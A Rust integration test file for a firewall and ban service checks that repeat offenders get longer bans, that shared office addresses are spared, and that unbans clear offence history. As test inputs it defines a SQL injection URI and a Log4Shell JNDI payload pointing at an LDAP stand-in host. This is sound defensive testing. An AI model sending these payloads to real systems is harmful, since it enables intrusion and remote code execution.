//! An address that offends again after its ban ended is banned for longer, whatever User-Agent it
//! shows and whichever detector catches it.

use std::net::{IpAddr, SocketAddr};
use std::path::Path;
use std::sync::Arc;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use axum::http::StatusCode;
use haldir_core::{
    ActorKey, CanaryEngine, CanaryId, CanaryKind, DEFAULT_HTTP_ROUTE_SCOPE, DeploymentMode,
    EnforcementAction, EnforcementCommand, HaldirConfig, KeyRing, OffenseRecord, PeerUnbanTarget,
    WafMode,
};
use haldir_enforce::{BanTable, PeerMeshClient, PeerTlsClientConfig};
use haldir_http::{HaldirHttpServer, HttpDeps, HttpServerConfig};
use haldir_storage::SqliteStore;
use ipnet::IpNet;
use tokio::sync::watch;

const NODE_SECRET: [u8; 32] = [0x33; 32];
const CANARY_SECRET: [u8; 32] = [0x5B; 32];
const SQLI: &str = "/login?id=1%27+OR+%271%27=%271";
const LOG4SHELL: &str = "/?x=$%7Bjndi:ldap://example.com/a%7D";
const PEER_SECRET: &[u8] = b"repeat-offender-peer-secret-0123456789";
const BASE_TTL_SECS: u64 = 1;

fn now_ms() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).expect("clock after epoch").as_millis() as u64
}

fn policy() -> HaldirConfig {
    let mut cfg = HaldirConfig {
        mode: DeploymentMode::ForwardAuth,
        shadow_mode: false,
        nat_safe_inline_blocking: true,
        trusted_proxies: vec!["127.0.0.1/8".parse::<IpNet>().expect("parse trusted cidr")],
        ..HaldirConfig::default()
    };
    cfg.http.listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.admin_listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    cfg.http.peer_listen_addr = Some("127.0.0.1:0".to_owned());
    cfg.enforce.peer_secret_env = Some("HALDIR_PEER_SECRET".to_owned());
    cfg.http.exploit_traps = true;
    cfg.waf.enabled = true;
    cfg.waf.mode = WafMode::Tarpit;
    cfg.classifier.tarpit_ttl_secs = BASE_TTL_SECS;
    cfg.classifier.block_ttl_secs = BASE_TTL_SECS;
    cfg
}

/// Same policy with production-like TTLs, for tests that never wait for a ban to end.
fn slow_policy() -> HaldirConfig {
    let mut cfg = policy();
    cfg.classifier.tarpit_ttl_secs = 1_800;
    cfg.classifier.block_ttl_secs = 3_600;
    cfg
}

/// An address that has served `offense_count` bans, the last of which has just ended.
fn served(network: &str, offense_count: u32) -> OffenseRecord {
    let ended = now_ms() - 1;
    OffenseRecord {
        network: network.parse().expect("test network"),
        offense_count,
        epoch_until_ms: ended,
        last_ban_until_ms: ended,
    }
}

struct Node {
    check: SocketAddr,
    admin: SocketAddr,
    peer: SocketAddr,
    store: Option<SqliteStore>,
    bans: Arc<BanTable>,
    client: reqwest::Client,
    stop: watch::Sender<bool>,
    task: tokio::task::JoinHandle<Result<(), haldir_http::HttpError>>,
}

impl Node {
    fn start(policy: HaldirConfig, db: Option<&Path>) -> Self {
        let bans = Arc::new(BanTable::new(policy.allowlist_cidrs.clone()));
        let store = db.map(|path| SqliteStore::open(path).expect("open store"));
        let deps = HttpDeps {
            ban_table: Arc::clone(&bans),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, CANARY_SECRET, Vec::new()),
                Vec::new(),
            )),
            store: store.clone(),
            llm: None,
            ingest_secret: None,
            node_secret: NODE_SECRET,
            metrics_renderer: None,
        };
        let server = HaldirHttpServer::bind(
            HttpServerConfig::new(policy).with_peer_secret(Some(PEER_SECRET.to_vec())),
            deps,
        ).expect("bind");
        let check = server.check_addr().expect("check addr");
        let admin = server.admin_addr();
        let peer = server.peer_addr().expect("peer addr");
        let (stop, stopped) = watch::channel(false);
        let task = tokio::spawn(server.serve(stopped));
        Self { check, admin, peer, store, bans, client: reqwest::Client::new(), stop, task }
    }

    async fn request(&self, ip: &str, ua: &str, uri: &str) -> StatusCode {
        self.send(ip, ua, "GET", uri).await
    }

    async fn send(&self, ip: &str, ua: &str, method: &str, uri: &str) -> StatusCode {
        self.client
            .get(format!("http://{}/_haldir/check", self.check))
            .header("X-Forwarded-For", ip)
            .header("X-Forwarded-Method", method)
            .header("X-Forwarded-Uri", uri)
            .header("User-Agent", ua)
            .send()
            .await
            .expect("check request")
            .status()
    }

    /// Seconds left on the longest ban of `ip`, rounded up.
    fn longest_ban_secs(&self, ip: &str) -> u64 {
        let now = now_ms();
        let bans = self.bans.list_active(now);
        bans.iter()
            .filter(|b| b.target == ip || b.target.starts_with(&format!("{ip} ")))
            .map(|b| (b.expires_at_ms - now).div_ceil(1_000))
            .max()
            .unwrap_or(0)
    }

    async fn wait_until_free(&self, ip: &str) {
        let deadline = tokio::time::Instant::now() + Duration::from_secs(20);
        while self.longest_ban_secs(ip) > 0 {
            assert!(tokio::time::Instant::now() < deadline, "the ban of {ip} never ended");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }

    async fn admin_unban(&self, payload: serde_json::Value) {
        let resp = self
            .client
            .post(format!("http://{}/_haldir/admin/unban", self.admin))
            .header("content-type", "application/json")
            .body(payload.to_string())
            .send()
            .await
            .expect("admin unban");
        assert_eq!(resp.status(), StatusCode::OK);
    }

    async fn saved_offenses(&self) -> Vec<OffenseRecord> {
        self.store.as_ref().expect("store").load_offenses_async(10).await.expect("load offences")
    }

    async fn stop(self) {
        let _ = self.stop.send(true);
        self.task.await.expect("join").expect("serve");
    }
}

fn peer_client(node: &Node) -> PeerMeshClient {
    let peer_url = format!("http://{}", node.peer);
    PeerMeshClient::new(
        std::slice::from_ref(&peer_url),
        PEER_SECRET.to_vec(),
        "peer-node".to_owned(),
        Duration::from_secs(2),
        &PeerTlsClientConfig::default(),
        None,
    )
    .expect("peer client")
}

fn parse(ip: &str) -> IpAddr {
    ip.parse().expect("test ip")
}

/// Bans of three successive offences, each with a new User-Agent.
async fn three_offences(nat_safe: bool, ip: &str, uri: &str) -> Vec<u64> {
    let mut cfg = policy();
    cfg.nat_safe_inline_blocking = nat_safe;
    let node = Node::start(cfg, None);
    let mut bans = Vec::new();
    for round in 1..=3 {
        assert_eq!(node.request(ip, &format!("agent/{round}"), uri).await, StatusCode::FORBIDDEN);
        bans.push(node.longest_ban_secs(ip));
        assert_eq!(node.bans.has_active_ip_rule(parse(ip), now_ms()), !nat_safe, "same scope as before");
        node.wait_until_free(ip).await;
    }
    node.stop().await;
    bans
}

#[tokio::test]
async fn bans_grow_across_user_agents_for_waf_findings_and_traps_in_both_actor_modes() {
    // Keyed by address, traps already escalated; keyed by session, a new User-Agent reset them.
    let (a, b, c, d) = tokio::join!(
        three_offences(false, "198.51.100.10", SQLI),
        three_offences(true, "198.51.100.10", SQLI),
        three_offences(false, "198.51.100.10", LOG4SHELL),
        three_offences(true, "198.51.100.10", LOG4SHELL),
    );
    assert_eq!([a, b, c, d], [[1, 2, 4], [1, 2, 4], [1, 2, 4], [1, 2, 4]]);
}

#[tokio::test]
async fn waf_findings_exploit_traps_and_canaries_share_one_history() {
    let node = Node::start(policy(), None);
    let ip = "198.51.100.11";
    let canary = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new())
        .mint_stateless(CanaryKind::Route, CanaryId([7; 8]), DEFAULT_HTTP_ROUTE_SCOPE);

    assert_eq!(node.request(ip, "agent/1", SQLI).await, StatusCode::FORBIDDEN);
    assert_eq!(node.longest_ban_secs(ip), 1);
    node.wait_until_free(ip).await;

    assert_eq!(node.request(ip, "agent/2", LOG4SHELL).await, StatusCode::FORBIDDEN);
    assert_eq!(node.longest_ban_secs(ip), 2);
    node.wait_until_free(ip).await;

    assert_eq!(node.request(ip, "agent/3", &format!("/admin/{canary}")).await, StatusCode::FORBIDDEN);
    assert_eq!(node.longest_ban_secs(ip), 4);
    node.stop().await;
}

#[tokio::test]
async fn a_burst_inside_one_ban_is_one_offence() {
    let node = Node::start(slow_policy(), None);
    let ip = "198.51.100.12";
    let attacks = (0..8).map(|n| {
        let uri = if n % 2 == 0 { SQLI } else { LOG4SHELL };
        let ua = format!("agent/{}", n % 2);
        let node = &node;
        async move { node.request(ip, &ua, uri).await }
    });
    for status in futures_util::future::join_all(attacks).await {
        assert_eq!(status, StatusCode::FORBIDDEN);
    }
    assert_eq!(node.bans.offense_count(parse(ip), now_ms(), &slow_policy()), 1);
    assert_eq!(node.longest_ban_secs(ip), 1_800);
    node.stop().await;
}

#[tokio::test]
async fn ban_length_stops_at_the_configured_maximum() {
    let node = Node::start(slow_policy(), None);
    node.bans.restore_offenses([served("198.51.100.13/32", 200)]);
    node.request("198.51.100.13", "agent/1", SQLI).await;
    assert_eq!(node.longest_ban_secs("198.51.100.13"), 86_400);
    node.stop().await;
}

#[tokio::test]
async fn a_quiet_address_starts_over() {
    let mut cfg = slow_policy();
    cfg.classifier.offense_decay_secs = 60;
    let node = Node::start(cfg, None);
    let mut forgotten = served("198.51.100.14/32", 5);
    forgotten.last_ban_until_ms -= 60_000;
    node.bans.restore_offenses([forgotten, served("198.51.100.15/32", 1)]);
    node.request("198.51.100.14", "agent/1", SQLI).await;
    node.request("198.51.100.15", "agent/1", SQLI).await;
    assert_eq!(node.longest_ban_secs("198.51.100.14"), 1_800);
    assert_eq!(node.longest_ban_secs("198.51.100.15"), 3_600);
    node.stop().await;
}

/// A busy office is not an attacker: the bans of a volume limit never grow, and leave no history.
#[tokio::test]
async fn volume_limits_ban_for_the_base_time_every_time() {
    for (login_limit, rpm, method, uri) in [(2, 0, "POST", "/login"), (0, 2, "GET", "/shop/")] {
        let mut cfg = slow_policy();
        cfg.nat_safe_inline_blocking = false;
        cfg.waf.login_attempt_limit = login_limit;
        cfg.waf.rate_limit_rpm = rpm;
        let node = Node::start(cfg.clone(), None);
        let ip = "198.51.100.40";
        node.bans.restore_offenses([served(&format!("{ip}/32"), 3)]);
        for _ in 0..10 {
            node.send(ip, "agent/1", method, uri).await;
        }
        assert_eq!(node.longest_ban_secs(ip), 1_800, "{method} {uri}");
        assert_eq!(node.bans.offense_count(parse(ip), now_ms(), &cfg), 3, "{method} {uri}");
        node.stop().await;
    }
}

/// An office behind one address, over the limit together: whoever goes on is banned, but only that
/// session, and nobody who comes back when it is quiet again.
#[tokio::test]
async fn a_volume_limit_never_bans_a_shared_address() {
    for (login_limit, rpm, method, uri) in [(2, 0, "POST", "/login"), (0, 2, "GET", "/shop/")] {
        let mut cfg = slow_policy();
        cfg.enforce.ipv6_prefix_ban_len = Some(64);
        cfg.waf.login_attempt_limit = login_limit;
        cfg.waf.rate_limit_rpm = rpm;
        let node = Node::start(cfg, None);
        for ip in ["198.51.100.41", "2001:db8:0:41::1"] {
            for n in 0..8 {
                node.send(ip, &format!("colleague/{n}"), method, uri).await;
            }
            // Each of them is contained for itself, also one that shows a new name for each request.
            assert_eq!(node.send(ip, "rotating/1", method, uri).await, StatusCode::FORBIDDEN, "{ip} {uri}");
            for n in 2..8 {
                assert_eq!(node.request(ip, &format!("colleague/{n}"), "/a.css").await, StatusCode::FORBIDDEN, "{ip} {uri}");
            }
            assert_eq!(node.request(ip, "colleague/9", "/a.css").await, StatusCode::OK, "{ip} {uri}");
            assert!(!node.bans.has_active_ip_rule(parse(ip), now_ms()), "{ip} {uri}");
            assert!(!node.bans.has_active_cidr_rule("2001:db8:0:41::/64".parse().expect("net"), now_ms()), "{ip} {uri}");
        }
        // An attack still adds up.
        for n in 0..3 {
            node.request("198.51.100.42", &format!("attacker/{n}"), SQLI).await;
        }
        assert!(node.bans.has_active_ip_rule(parse("198.51.100.42"), now_ms()));
        node.stop().await;
    }
}

/// Otherwise the first sign-in after an unban would bring the ban straight back.
#[tokio::test]
async fn an_unban_also_gives_back_the_sign_in_allowance() {
    let mut cfg = slow_policy();
    cfg.nat_safe_inline_blocking = false;
    cfg.waf.login_attempt_limit = 2;
    cfg.enforce.ipv6_prefix_ban_len = Some(64);
    let node = Node::start(cfg, None);
    let peer = peer_client(&node);
    let net = |s: &str| s.parse::<IpNet>().expect("net");
    let cases = [
        ("198.51.100.50", None, "198.51.100.50/32"),
        ("198.51.100.51", None, "198.51.100.48/28"),
        ("198.51.100.52", Some(PeerUnbanTarget::Ip(parse("198.51.100.52"))), ""),
        ("198.51.100.53", Some(PeerUnbanTarget::Cidr(net("198.51.100.53/32"))), ""),
        ("2001:db8:7::5", None, "2001:db8:7::/64"),
    ];
    for (ip, by_peer, cidr) in cases {
        for _ in 0..3 {
            node.send(ip, "agent/1", "POST", "/login").await;
        }
        assert_eq!(node.request(ip, "agent/1", "/").await, StatusCode::FORBIDDEN, "{ip} is banned");
        match by_peer {
            Some(target) => assert!(peer.push_unban(target, now_ms()).await.iter().all(|r| r.ok)),
            None if ip == "198.51.100.50" => node.admin_unban(serde_json::json!({ "ip": ip })).await,
            None => node.admin_unban(serde_json::json!({ "cidr": cidr })).await,
        }
        // Address bans inside a wider network are lifted one by one.
        node.admin_unban(serde_json::json!({ "ip": ip })).await;
        assert_eq!(node.send(ip, "agent/1", "POST", "/login").await, StatusCode::OK, "{ip}");
    }
    node.stop().await;
}

/// Sign-ins are counted under the plain IPv4 address, whichever way the operator writes the network.
#[tokio::test]
async fn an_unban_of_an_ipv4_mapped_network_gives_back_the_sign_in_allowance() {
    let mut cfg = slow_policy();
    cfg.nat_safe_inline_blocking = false;
    cfg.waf.login_attempt_limit = 2;
    let node = Node::start(cfg, None);
    for (ip, cidr) in [("198.51.100.60", "198.51.100.48/28"), ("198.51.100.61", "::ffff:198.51.100.48/124")] {
        for _ in 0..3 {
            node.send(ip, "agent/1", "POST", "/login").await;
        }
        assert_eq!(node.request(ip, "agent/1", "/").await, StatusCode::FORBIDDEN, "{ip} is banned");
        // Lift the address ban in the table alone, so only the network unban can clear the counter.
        node.bans.unban_ip(parse(ip));
        node.admin_unban(serde_json::json!({ "cidr": cidr })).await;
        assert_eq!(node.send(ip, "agent/1", "POST", "/login").await, StatusCode::OK, "{cidr}");
    }
    node.stop().await;
}

#[tokio::test]
async fn an_unban_clears_the_history_in_memory_and_on_disk() {
    let dir = tempfile::tempdir().expect("tempdir");
    let node = Node::start(slow_policy(), Some(&dir.path().join("haldir.db")));
    let peer = peer_client(&node);

    let ips = ["198.51.100.20", "198.51.100.21", "198.51.100.22", "198.51.100.23"];
    // Canaries keep state per session too, so they check that nothing of it survives.
    for (ip, uri) in ips.iter().zip([SQLI, LOG4SHELL, LOG4SHELL, LOG4SHELL]) {
        node.bans.restore_offenses([served(&format!("{ip}/32"), 3)]);
        node.request(ip, "agent/1", uri).await;
        assert_eq!(node.longest_ban_secs(ip), 14_400);
    }
    let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
    while node.saved_offenses().await.len() < ips.len() {
        assert!(tokio::time::Instant::now() < deadline, "offences were not saved");
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(node.saved_offenses().await.iter().all(|r| r.offense_count == 4));

    let one = |ip: &str| PeerUnbanTarget::Ip(parse(ip));
    let net = |ip: &str| format!("{ip}/32").parse::<IpNet>().expect("net");
    node.admin_unban(serde_json::json!({ "ip": ips[0] })).await;
    node.admin_unban(serde_json::json!({ "ip": ips[1] })).await;
    for target in [one(ips[2]), PeerUnbanTarget::Cidr(net(ips[3]))] {
        assert!(peer.push_unban(target, now_ms()).await.iter().all(|r| r.ok), "peer unban");
    }
    assert!(node.saved_offenses().await.is_empty());

    // An offence dated in the millisecond of the unban is refused on purpose.
    tokio::time::sleep(Duration::from_millis(5)).await;
    for ip in ips {
        assert_eq!(node.bans.offense_count(parse(ip), now_ms(), &slow_policy()), 0);
        // A network unban does not lift session bans, so use a session that has none.
        node.request(ip, "agent/2", LOG4SHELL).await;
        assert_eq!(node.bans.offense_count(parse(ip), now_ms(), &slow_policy()), 1);
    }
    assert_eq!(node.longest_ban_secs(ips[2]), 1_800);
    node.stop().await;
}

/// A /32 is one address, so the bans on its sessions go as well.
#[tokio::test]
async fn an_unban_by_host_prefix_lifts_session_bans() {
    let node = Node::start(slow_policy(), None);
    let peer = peer_client(&node);
    for (ip, by_peer) in [("198.51.100.60", false), ("198.51.100.61", true)] {
        let host = format!("{ip}/32");
        node.request(ip, "agent/1", LOG4SHELL).await;
        assert_eq!(node.request(ip, "agent/1", "/").await, StatusCode::FORBIDDEN, "{ip}");
        if by_peer {
            let target = PeerUnbanTarget::Cidr(host.parse().expect("net"));
            assert!(peer.push_unban(target, now_ms()).await.iter().all(|r| r.ok), "peer unban");
        } else {
            node.admin_unban(serde_json::json!({ "cidr": host })).await;
        }
        // A ban made in the same millisecond as the unban counts as older than it.
        tokio::time::sleep(Duration::from_millis(5)).await;
        assert_eq!(node.request(ip, "agent/1", "/").await, StatusCode::OK, "{ip} is still banned");
        node.request(ip, "agent/1", LOG4SHELL).await;
        assert_eq!(node.request(ip, "agent/1", "/").await, StatusCode::FORBIDDEN, "{ip}: the trap did not ban");
    }
    node.stop().await;
}

/// Session bans issued `age_secs` ago for ten hours, like those of a repeat offender.
fn long_session_bans(node: &Node, ip: &str, count: u8, age_secs: u64) {
    for n in 0..count {
        let actor = ActorKey::Session { ip: parse(ip), fingerprint: [n + 1; 16] };
        let action = EnforcementAction::TarpitIp { actor, ttl_secs: 36_000 };
        let at = now_ms() - age_secs * 1_000;
        node.bans.apply(&EnforcementCommand::new(action, None, 1, at, 36_000), now_ms());
    }
}

#[tokio::test]
async fn longer_session_bans_do_not_add_up_to_an_address_ban() {
    let node = Node::start(slow_policy(), None);
    assert_eq!(slow_policy().classifier.nat_escalation_sessions, 3);
    let (office, attacker) = ("198.51.100.30", "198.51.100.31");
    // Two sessions banned an hour ago would be free by now with the 30-minute base TTL.
    long_session_bans(&node, office, 2, 3_600);
    long_session_bans(&node, attacker, 2, 60);
    for ip in [office, attacker] {
        node.bans.restore_offenses([served(&format!("{ip}/32"), 3)]);
        node.request(ip, "agent/1", SQLI).await;
    }
    assert!(!node.bans.has_active_ip_rule(parse(office), now_ms()));
    assert_eq!(node.request(office, "colleague/1", "/").await, StatusCode::OK);
    assert!(node.bans.has_active_ip_rule(parse(attacker), now_ms()), "today's rule still applies");
    node.stop().await;
}

#[tokio::test]
async fn ipv6_history_follows_the_configured_prefix() {
    let mut cfg = slow_policy();
    cfg.enforce.ipv6_prefix_ban_len = Some(64);
    let node = Node::start(cfg, None);
    node.bans.restore_offenses([served("2001:db8:0:1::/64", 1)]);
    node.request("2001:db8:0:1::77", "agent/1", SQLI).await;
    node.request("2001:db8:0:2::77", "agent/1", SQLI).await;
    assert_eq!(node.longest_ban_secs("2001:db8:0:1::77"), 3_600);
    assert_eq!(node.longest_ban_secs("2001:db8:0:2::77"), 1_800);
    assert!(!node.bans.has_active_cidr_rule("2001:db8:0:1::/64".parse().expect("net"), now_ms()));
    node.stop().await;
}

/// The session bans that led to the ban of a prefix are older than its unban, so they are no reason
/// to ban it again.
#[tokio::test]
async fn sessions_from_before_a_prefix_unban_do_not_ban_the_prefix_again() {
    let mut cfg = slow_policy();
    cfg.enforce.ipv6_prefix_ban_len = Some(64);
    let node = Node::start(cfg, None);
    let prefix: IpNet = "2001:db8:0:9::/64".parse().expect("net");
    for n in 1..=3 {
        node.request(&format!("2001:db8:0:9::{n}"), "agent/1", LOG4SHELL).await;
    }
    assert!(node.bans.has_active_cidr_rule(prefix, now_ms()), "three sessions ban the prefix");

    node.admin_unban(serde_json::json!({ "cidr": prefix.to_string() })).await;
    tokio::time::sleep(Duration::from_millis(5)).await;
    node.request("2001:db8:0:9::4", "agent/1", LOG4SHELL).await;
    assert!(!node.bans.has_active_cidr_rule(prefix, now_ms()), "one new session undid the unban");
    assert_eq!(node.request("2001:db8:0:9::aa", "browser/1", "/").await, StatusCode::OK);

    for n in 5..=6 {
        node.request(&format!("2001:db8:0:9::{n}"), "agent/1", LOG4SHELL).await;
    }
    assert!(node.bans.has_active_cidr_rule(prefix, now_ms()), "three new sessions ban it again");
    node.stop().await;
}
